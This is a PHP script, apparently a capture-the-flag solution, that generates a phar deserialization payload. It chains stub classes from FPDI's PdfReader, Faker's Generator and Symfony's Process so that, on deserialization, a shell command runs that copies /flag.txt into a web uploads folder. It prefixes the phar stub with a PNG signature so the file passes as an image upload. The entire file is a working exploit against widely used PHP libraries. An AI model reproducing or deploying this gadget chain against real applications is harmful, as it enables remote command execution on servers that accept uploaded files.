<?php

namespace setasign\Fpdi\PdfReader {
    class PdfReader {
        public $parser;
        public function __construct($parser) {
            $this->parser = $parser;
        }
    }
}

namespace Faker {
    class Generator {
        protected $formatters = [];
        public function __construct($formatters) {
            $this->formatters = $formatters;
        }
    }
}

namespace Symfony\Component\Process {
    class Process {
        private $commandline; 
        private $status;      
        private $cwd;

        private $tty;
        private $pty;
        private $input;
        private $outputDisabled;

        private $timeout;

        public function __construct($cmd) {
            $this->commandline = $cmd;
            $this->status = 'ready';
            $this->cwd = '/tmp';

            $this->tty = false;
            $this->pty = false;
            $this->input = null;
            $this->outputDisabled = false;

            $this->timeout = 60;
        }
    }
}

namespace {
    echo "[-] Generating Payload...\n";

    // 1. Sink
    $cmd = "cp /flag.txt /var/www/html/uploads/";
    $process = new \Symfony\Component\Process\Process($cmd);

    // 2. Pivot
    $faker = new \Faker\Generator([
        'cleanUp' => [$process, 'run']
    ]);

    // 3. Entry point
    $entry = new \setasign\Fpdi\PdfReader\PdfReader($faker);

    // -- Creating --

    $pharFile = 'poc.phar';
    if (file_exists($pharFile)) unlink($pharFile);

    $phar = new Phar($pharFile);
    $phar->startBuffering();
    
    // Standard stub
    $PNG_SIGNATURE = "\x89PNG\r\n\x1a\n";
    $phar->setStub($PNG_SIGNATURE . '<?php __HALT_COMPILER(); ?>');
    
    // Payload
    $phar->setMetadata($entry);
    
    // Dummy file
    $phar->addFromString('test.txt', 'test');
    
    $phar->stopBuffering();

    echo "[+] Phar created: $pharFile\n";
    echo "[+] Chain: PdfReader -> Faker -> Symfony\\Process::run()\n";
}